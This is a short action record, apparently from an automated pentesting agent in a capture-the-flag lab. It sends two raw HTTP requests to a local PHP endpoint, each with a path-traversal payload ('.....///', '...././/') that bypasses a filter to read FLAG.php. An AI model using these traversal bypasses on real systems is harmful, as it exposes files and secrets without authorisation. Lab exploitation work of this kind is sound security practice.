# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"exploit_payload_a","params":{"max-body-size":1200,"packet":"GET /post.php?id=.....///.....///.....///.....///FLAG.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"发送经过验证的过滤绕过 payload 读取 /FLAG.php","tool_name":"do_http_request"},{"identifier":"exploit_payload_b","params":{"max-body-size":1200,"packet":"GET /post.php?id=...././/...././/...././/...././/FLAG.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"第二组等价绕过 payload 交叉验证","tool_name":"do_http_request"}],"identifier":"lfi_bypass_exploit"}
```

